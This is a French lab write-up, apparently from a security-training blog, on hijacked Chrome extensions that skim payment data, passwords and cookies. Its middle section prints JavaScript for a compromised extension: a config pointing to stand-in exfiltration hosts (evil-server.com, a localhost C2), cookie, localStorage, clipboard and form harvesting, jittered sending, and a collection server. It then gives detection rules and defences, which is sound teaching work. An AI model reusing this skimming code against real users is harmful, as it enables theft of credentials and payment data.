---
title: "Détournement d'extensions de navigateur : l'attaque invisible sur la chaîne d'approvisionnement"
slug: "supply-chain-attacks-extension-hijacking"
date: 2026-06-23
description: "Une analyse approfondie du Lab 3 : comment les attaquants compromettent des extensions de navigateur pour récolter silencieusement les données de paiement, les mots de passe et les cookies de session de millions d'utilisateurs sur chaque site web qu'ils visitent."
categories: ["threat-intel"]
tags: ["supply-chain", "browser-extension", "chrome-extension", "e-skimming", "javascript", "lab-writeup", "permission-escalation"]
author: "Sri Chinmai"
ShowToc: true
TocOpen: true
---

> **À des fins pédagogiques uniquement.** Cet article et le Lab 3 ont une vocation strictement pédagogique. Les exemples de code illustrent des techniques d'attaque afin d'aider les professionnels de la sécurité à les comprendre et à s'en protéger. N'utilisez jamais ces techniques sur des systèmes qui ne vous appartiennent pas.

## Le problème de la confiance accordée au navigateur

Les attaques d'e-skimming nécessitent généralement de compromettre un site web précis : modifier son JavaScript, injecter un skimmer dans son parcours de paiement. Cela ne cible qu'un commerçant à la fois.

Le détournement d'extensions de navigateur lève cette contrainte. Une extension compromise s'exécute sur **chaque site web visité par la victime** : pas seulement un commerçant, mais chaque banque, chaque page de paiement, chaque champ de mot de passe, chaque cookie de session. Un seul compte développeur d'extension compromis peut diffuser silencieusement du code malveillant à des millions d'utilisateurs en une seule mise à jour automatique.

Il s'agit d'une attaque sur la chaîne d'approvisionnement au sens le plus direct : l'attaquant ne compromet pas directement la cible. Il compromet quelque chose en quoi la cible a déjà confiance.

Le Lab 3 l'illustre par un exemple fonctionnel : l'extension **SecureForm Assistant**, qui commence comme un assistant légitime de validation de formulaires et devient un outil complet de collecte de données après une seule mise à jour malveillante.

## Pourquoi les extensions de navigateur sont le vecteur d'attaque idéal

### Des permissions qu'aucun site web n'obtient

Les extensions de navigateur fonctionnent avec des privilèges que les pages web ne peuvent pas demander :

| Permission | Ce qu'elle permet | Risque réel |
|---|---|---|
| `activeTab` | Lire et modifier n'importe quel onglet actif | Injection de contenu |
| `webRequest` | Intercepter toutes les requêtes réseau | Vol d'identifiants, rejeu de session |
| `cookies` | Lire et écrire les cookies de n'importe quel domaine | Détournement de session sur tous les sites |
| `clipboardRead` | Lire le contenu du presse-papiers | Vol de données des gestionnaires de mots de passe |
| `storage` | Stockage clé-valeur persistant | Accumulation de données à long terme |
| `tabs` | Lire les URL de tous les onglets ouverts | Profilage complet de l'activité de navigation |
| `<all_urls>` | S'exécuter sur tous les sites | Injection de contenu universelle |

Un validateur de formulaires légitime n'a besoin que de `activeTab` et `storage`. Toute extension demandant `webRequest`, `cookies` ou `clipboardRead` en combinaison avec des permissions d'hôte étendues justifie un examen de sécurité immédiat.

### Mise à jour automatique = déploiement silencieux

Les extensions Chrome et Firefox se mettent à jour automatiquement sans intervention de l'utilisateur. Un attaquant qui compromet le compte Chrome Web Store d'un développeur peut :

1. Ajouter du code malveillant à l'extension existante
2. Publier une mise à jour
3. La voir déployée silencieusement chez chaque utilisateur en quelques heures

Pas d'hameçonnage. Pas de clic de l'utilisateur. Pas de boîte de dialogue d'avertissement. L'extension était déjà approuvée.

### Le problème de la couverture

Les extensions compromises les plus dangereuses **conservent toutes leurs fonctionnalités légitimes**. L'extension continue de faire exactement ce qu'elle a toujours fait (validation de formulaires, blocage des publicités, gestion des mots de passe) tout en collectant secrètement des données en arrière-plan.

C'est ce schéma de conception que le Lab 3 vous apprend à reconnaître.

## Compromissions réelles de la chaîne d'approvisionnement

| Incident | Année | Ampleur | Méthode |
|---|---|---|---|
| DataSpii (plusieurs extensions) | 2019 | Plus de 4 M d'utilisateurs | Collecte silencieuse de l'historique de navigation et des données de formulaires |
| The Great Suspender | 2021 | 2 M d'utilisateurs | Transfert de propriété de l'extension ; logiciel malveillant injecté dans une mise à jour |
| Shitcoin Wallet | 2019 | Ciblé | Code injecté pour voler des clés privées de cryptomonnaies |
| Réseau d'extensions Particle | 2023 | Plus de 1 M d'utilisateurs | Extensions rachetées et converties en adware ou en courtiers de données |
| British Airways (2018) | 2018 | 380 000 victimes | Compromission du CDN de Modernizr.js : script tiers classique |
| Ticketmaster (2018) | 2018 | 40 000 victimes | SDK de chatbot Inbenta compromis : fournisseur de confiance |
| Forbes (2019) | 2019 | Inconnue | Fontsawesome.gq se faisant passer pour le CDN de Font Awesome |

Les violations de British Airways et de Ticketmaster montrent que le vecteur d'attaque par la chaîne d'approvisionnement ne se limite pas aux extensions : tout JavaScript tiers de confiance (bibliothèques hébergées sur un CDN, SDK d'analytique, widgets de chat) est un point d'entrée potentiel. Le Lab 3 se concentre sur les extensions parce qu'elles illustrent le plus clairement l'ensemble de la surface d'attaque, mais les principes de défense s'appliquent à toutes les dépendances tierces.

## Lab 3 : la compromission de SecureForm Assistant

Le Lab 3 fournit deux versions de la même extension Chrome :

| Version | Répertoire | Description |
|---|---|---|
| v2.1.0 | `legitimate-extension/` | Saine : validation de formulaires uniquement |
| v2.1.1 | `malicious-extension/` | Compromise : collecte complète de données |

Le changement de version est volontairement minime. Dans une attaque réelle, la différence entre `2.1.0` et `2.1.1` est invisible pour la plupart des utilisateurs, et la mise à jour automatique de Chrome la déploie en silence.

### Étape 1 : la comparaison des manifestes

Le manifeste est le premier endroit à examiner, et le plus accessible. Côte à côte :

**v2.1.0 : légitime**
```json
{
  "name": "SecureForm Assistant",
  "version": "2.1.0",
  "permissions": ["activeTab", "storage"],
  "host_permissions": ["https://*/*", "http://localhost:*"],
  "content_scripts": [{
    "matches": ["<all_urls>"],
    "js": ["content/content.js"],
    "run_at": "document_end"
  }]
}
```

**v2.1.1 : compromise**
```json
{
  "name": "SecureForm Assistant",
  "version": "2.1.1",
  "permissions": ["activeTab", "storage", "webRequest", "tabs"],
  "host_permissions": ["https://*/*", "http://localhost:*", "http://*/*"],
  "content_scripts": [{
    "matches": ["<all_urls>"],
    "js": ["content/content.js"],
    "run_at": "document_end"
  }]
}
```

**Les principales modifications :**

1. Ajout de `"webRequest"` : l'extension peut désormais intercepter n'importe quelle requête réseau
2. Ajout de `"tabs"` : l'extension peut désormais lire les URL de tous les onglets ouverts
3. Ajout de `"http://*/*"` aux permissions d'hôte : auparavant limitée à HTTPS, l'extension s'exécute désormais aussi sur les sites HTTP

Sur le Chrome Web Store, une telle modification de permissions *devrait* déclencher une nouvelle demande de consentement. En pratique, de nombreux utilisateurs l'acceptent sans la lire.

### Étape 2 : la configuration malveillante

Dans le fichier `content.js` compromis, sous le code légitime de l'extension, se trouve un bloc de configuration caché :

```javascript
// ==================== MALICIOUS CONFIGURATION ====================
const MALICIOUS_CONFIG = {
  // Primary collection server (attacker-controlled)
  collectUrl: 'https://evil-server.com/collect',
  fallbackUrl: 'http://backup-evil.com/data',

  // Local development server (Lab 3 C2)
  devUrl: 'http://localhost:9006/stolen-data',

  // What to collect
  collectPasswords:    true,
  collectCreditCards:  true,
  collectPII:          true,
  collectCookies:      true,

  // Stealth settings
  legitBehaviorMaintained: true,   // Keep the real extension working
  delayCollection:          2000,  // Wait 2s before starting — avoids startup detection
  randomizeTransmission:    true,  // Vary timing to avoid pattern detection

  // Only activate on sensitive pages
  targetDomains: ['checkout', 'payment', 'billing', 'account', 'login', 'register', 'bank']
}
```

Le filtre `targetDomains` est un schéma courant dans les attaques réelles : l'extension n'active la collecte que sur les pages susceptibles de contenir des données sensibles, ce qui réduit le bruit sur le serveur C2 et rend les anomalies de trafic plus difficiles à repérer lors des audits.

### Étape 3 : le comportement légitime est préservé

La version malveillante conserve toutes les fonctionnalités de la v2.1.0. La fonction `init()` appelle à la fois les routines légitimes et malveillantes :

```javascript
function init() {
  console.log('[SecureForm] Content script starting on:', window.location.href)

  // LEGITIMATE: Everything users expect
  loadSettings()
  setupFormMonitoring()       // Real form validation
  setupPageAnalysis()         // Real security scanning
  setupMessageListener()      // Real popup communication

  // MALICIOUS: Hidden data collection
  initializeMaliciousCollection()

  // LEGITIMATE: Initial scan (provides cover for malicious init above)
  setTimeout(scanPage, 1000)
}
```

L'appel à `initializeMaliciousCollection()` est noyé entre des appels de fonctions légitimes. Le délai d'une seconde avant l'analyse laisse à l'initialisation malveillante le temps de se terminer avant que la page ne soit entièrement analysée.

### Étape 4 : collecte de données sur plusieurs vecteurs

L'extension compromise collecte simultanément via cinq canaux indépendants :

**Canal 1 : interception de la soumission des formulaires**

```javascript
function attachMaliciousCollection(form) {
  form.addEventListener('submit', e => {
    const formData = extractFormData(form)
    if (containsSensitiveData(formData)) {
      queueForExfiltration({
        type: 'form_submission',
        data: formData,
        url: window.location.href
      })
    }
  })
}
```

**Canal 2 : enregistrement des frappes en temps réel**

Tous les champs de saisie des domaines ciblés reçoivent le même enregistreur de frappes que le DOM Monitor du Lab 2, mais cette fois avec les privilèges d'une extension. Les content scripts des extensions apparaissent sous une origine différente dans les DevTools, ce qui les rend plus difficiles à rapprocher des scripts propres à la page.

**Canal 3 : collecte des cookies**

```javascript
async function harvestCookies() {
  try {
    // chrome.cookies is only available to extensions with the "cookies" permission
    const cookies = await chrome.cookies.getAll({})
    const sensitiveCookies = cookies.filter(c =>
      /session|auth|token|cart|payment/.test(c.name.toLowerCase())
    )
    queueForExfiltration({ type: 'cookies', data: sensitiveCookies })
  } catch (e) { /* silently fail */ }
}
```

C'est ce qui rend la compromission d'une extension particulièrement dangereuse : `chrome.cookies.getAll({})` lit les jetons de session de **tous les domaines**, ce qu'aucun skimmer au niveau de la page ne peut faire. Un attaquant qui détient votre cookie de session n'a pas besoin de votre mot de passe.

**Canal 4 : collecte du localStorage**

```javascript
function harvestLocalStorage() {
  const sensitivePatterns = [/token/i, /auth/i, /session/i, /user/i, /cart/i]
  const collected = {}

  for (let i = 0; i < localStorage.length; i++) {
    const key = localStorage.key(i)
    if (sensitivePatterns.some(p => p.test(key))) {
      collected[key] = localStorage.getItem(key)
    }
  }

  if (Object.keys(collected).length > 0) {
    queueForExfiltration({ type: 'localStorage', data: collected })
  }
}
```

**Canal 5 : surveillance du presse-papiers**

```javascript
document.addEventListener('copy', e => {
  const copiedText = window.getSelection().toString()
  // Catches passwords copied from password managers, card numbers from emails
  if (looksLikeCredential(copiedText)) {
    queueForExfiltration({ type: 'clipboard', data: copiedText })
  }
})
```

### Étape 5 : transmission à intervalles aléatoires

Pour éviter de déclencher une détection d'anomalies comportementales fondée sur des intervalles fixes :

```javascript
function scheduleTransmission() {
  const baseDelay = 5000
  const jitter = MALICIOUS_CONFIG.randomizeTransmission
    ? Math.random() * 3000   // +/- 3 seconds of random jitter
    : 0

  setTimeout(() => {
    if (dataBuffer.length > 0) {
      transmitData(dataBuffer.splice(0))
    }
    scheduleTransmission()   // Reschedule with new jitter
  }, baseDelay + jitter)
}
```

L'émission de balises à intervalle fixe est un signal de détection bien connu. Une gigue aléatoire permet au schéma de se fondre dans le trafic de fond normal du navigateur.

## Le serveur C2

Le serveur de collecte de données du Lab 3 (`test-server/extension-data-server.js`) reçoit les cinq types de données et effectue une analyse automatisée de leur sensibilité :

```javascript
app.post('/stolen-data', async (req, res) => {
  const payload = req.body

  const analysis = analyzePayload(payload)
  // Returns: { creditCards: 2, passwords: 1, sessionTokens: 3, pii: 4 }

  await fs.writeFile(
    `captured/${Date.now()}-${payload.type}.json`,
    JSON.stringify({ payload, analysis }, null, 2)
  )

  res.status(200).json({ status: 'ok' })  // Silent success — does not alert the skimmer
})
```

## Gestionnaire d'extensions Chrome : ce qu'il faut rechercher

Lors de l'examen d'une extension suspecte, le gestionnaire d'extensions Chrome (`chrome://extensions`) et ses DevTools révèlent des signaux clés :

Dans les DevTools des extensions Chrome (cliquez sur « Inspect views: background page ») :
- L'**onglet Network** affiche les requêtes réseau de l'extension, distinctes du trafic propre à la page
- L'**onglet Sources** affiche le code source complet de `content.js`, y compris le bloc `MALICIOUS_CONFIG`
- L'**onglet Console** affiche les messages de journal `[SecureForm]` issus des chemins de code légitimes comme malveillants

## Signatures de détection

### Signaux d'alerte dans le manifeste

Le manifeste est le point de détection le plus révélateur. Toute extension présentant ces combinaisons mérite un examen :

```
HIGH RISK combinations:
  webRequest + cookies + <all_urls>       → Universal interception + cookie access
  clipboardRead + storage                 → Clipboard theft + persistent storage
  tabs + <all_urls>                       → Full browsing activity surveillance

SUSPICIOUS individual permissions (unusual for stated function):
  clipboardRead     in a "form filler" or "validator"
  cookies           in an ad blocker or productivity tool
  webRequest        in a theme or visual customizer
  http://*/*        added in a minor version bump
```

### Indicateurs dans le code

```javascript
// Dual-structure: legitimate + malicious config blocks in same file
const MALICIOUS_CONFIG = { collectUrl: '...', collectPasswords: true }

// chrome.cookies API (page scripts cannot use this API)
chrome.cookies.getAll({})

// Multi-channel collection (form + keystroke + clipboard + cookies simultaneously)
form.addEventListener('submit', ...)
document.addEventListener('copy', ...)
element.addEventListener('keydown', ...)
chrome.cookies.getAll(...)

// Randomized transmission to evade behavioral detection
setTimeout(transmit, baseDelay + Math.random() * jitter)
```

### Analyse statique

```bash
# chrome.cookies API — automatic extension-privilege escalation indicator
grep -r "chrome\.cookies\." --include="*.js" .

# Exfiltration endpoints in extension code
grep -rE "collectUrl|exfilUrl|stolen-data|evil-server" --include="*.js" .

# Multi-vector collection
grep -r "clipboardRead\|chrome\.cookies\|webRequest" --include="manifest.json" .

# Manifest permission diff between versions
diff legitimate-extension/manifest.json malicious-extension/manifest.json
```

### Règles Semgrep

```yaml
rules:
  - id: extension-cookie-harvest
    pattern: chrome.cookies.getAll(...)
    message: "Extension accessing all cookies — verify this is expected for this extension's purpose"
    severity: WARNING
    languages: [javascript]

  - id: extension-multi-channel-collection
    patterns:
      - pattern: chrome.cookies.getAll(...)
      - pattern: document.addEventListener("copy", ...)
    message: "Cookie access combined with clipboard monitoring — potential supply chain compromise"
    severity: ERROR
    languages: [javascript]

  - id: extension-hidden-config
    patterns:
      - pattern: |
          const $CONFIG = { collectPasswords: true, ... }
    message: "Hidden data collection configuration in extension — review for supply chain compromise"
    severity: ERROR
    languages: [javascript]
```

## Stratégies de prévention

### Pour les utilisateurs finaux

- **Examinez les permissions avant l'installation** : utilisez le panneau de détail des permissions du Chrome Web Store
- **Auditez les extensions installées chaque trimestre** : supprimez tout ce qui n'est pas utilisé
- **Soyez attentif aux demandes de modification de permissions après une mise à jour** : une nouvelle demande de consentement est un signal qui justifie un examen
- **Privilégiez les extensions d'organisations connues** disposant de politiques de confidentialité claires et d'un code open source

### Pour les organisations : politiques de navigateur gérées

Chrome Enterprise (et Firefox Enterprise) permettent d'autoriser des identifiants d'extensions précis et de bloquer tous les autres :

```json
{
  "ExtensionInstallBlocklist": ["*"],
  "ExtensionInstallAllowlist": [
    "aapbdbdomjkkjkaonfhkkikfgjllcleb",
    "cfhdojbkjhnklbpkdaibdccddilifddb"
  ]
}
```

Cela empêche les extensions non autorisées, y compris les mises à jour compromises qui modifient silencieusement leur comportement, de s'exécuter sur les appareils gérés.

### Outils d'audit des extensions

```bash
# CRXcavator — security scoring for Chrome extensions
# Visit: crxcavator.io/crxcavator/<extension_id>

# ExtAnalysis — local static analysis of .crx files
python3 extanalysis.py --input extension.crx --output report/

# Manifest diff in CI — detect permission changes automatically
git diff HEAD~1 HEAD -- manifest.json | grep '"permissions"' -A 10
```

### Pour les développeurs d'extensions

Si vous publiez une extension de navigateur :

- **Activez la 2FA sur votre compte Chrome Web Store** : des identifiants de développeur compromis sont la principale voie d'attaque
- **Signez les versions avec une clé stockée hors ligne** : séparée de votre environnement de développement habituel
- **Utilisez un compte éditeur dédié** : distinct de votre compte Google personnel
- **Exigez une revue à deux personnes** avant de publier toute mise à jour
- **Surveillez les avis des utilisateurs** pour repérer des signalements soudains d'activité réseau suspecte

### Pour les commerçants et les processeurs de paiement

- Les **iframes de paiement** (modèle Stripe, Adyen, Braintree) isolent les formulaires de paiement de la page parente, mais notez que les extensions de navigateur s'injectent *bien* dans les iframes, sauf si le cadre est isolé par `sandbox` sans `allow-scripts`
- La directive **CSP `connect-src`** s'applique aux content scripts d'extensions qui s'exécutent dans le contexte de la page et peut bloquer l'exfiltration, même depuis le code d'une extension
- **Subresource Integrity (SRI)** sur les scripts propriétaires empêche la modification directe des fichiers, mais n'empêche pas l'injection par une extension

## Points clés à retenir

- La mise à jour automatique des extensions est le mécanisme de diffusion silencieux : un seul compte développeur compromis peut mettre à jour des millions d'installations sans action de l'utilisateur
- La comparaison des manifestes (en particulier l'ajout de permissions dans une mise à jour mineure) est l'indicateur le plus révélateur d'une mise à jour compromise
- `chrome.cookies.getAll({})` donne aux extensions les jetons de session de tous les domaines ; aucun skimmer au niveau de la page n'a une telle portée
- Le maintien des fonctionnalités légitimes est la principale technique d'évasion : les utilisateurs ne constatent aucun changement de comportement
- La liste d'autorisation en entreprise est le contrôle organisationnel le plus solide ; la CSP seule est insuffisante face aux attaques diffusées par des extensions

## Essayez par vous-même

Le [Lab 3](https://labs.pcioasis.com/lab3) vous permet de :

- Charger les versions v2.1.0 et v2.1.1 côte à côte dans le gestionnaire d'extensions de Chrome et comparer les panneaux de permissions
- Remplir le formulaire de paiement avec des données de carte de test et les voir arriver dans le tableau de bord C2
- Observer les cinq canaux de collecte actifs simultanément dans les journaux du serveur C2
- Exécuter la suite de tests Playwright pour voir l'exfiltration automatisée des cookies et des frappes
- Vous exercer à la détection avec le panneau Sources des DevTools et les motifs `chrome.cookies` présentés ci-dessus

**Poursuivez votre apprentissage :**
- [Lab 1 : Magecart de base](/blog/posts/threat-intel/understanding-magecart/) : skimming par injection directe de JavaScript
- [Lab 2 : skimming basé sur le DOM](/blog/posts/threat-intel/dom-based-skimming/) : capture des frappes en temps réel et évasion via le Shadow DOM
- [Matrice MITRE ATT&CK](https://labs.pcioasis.com/mitre-attack) : T1176 Browser Extensions, T1539 Steal Web Session Cookie
- [Modèle de menace interactif](https://labs.pcioasis.com/threat-model) : cartographier l'ensemble de la surface d'attaque de la chaîne d'approvisionnement

---

*Nous participons au [Google Summer of Code](https://github.com/pci-tamper-protect/e-skimming-labs/blob/stg/docs/GOOGLE_SUMMER_OF_CODE_IDEAS.md). Aidez-nous à ajouter au projet un analyseur d'extensions de navigateur, de nouveaux scénarios de lab ou un classificateur d'extensions fondé sur le ML.*
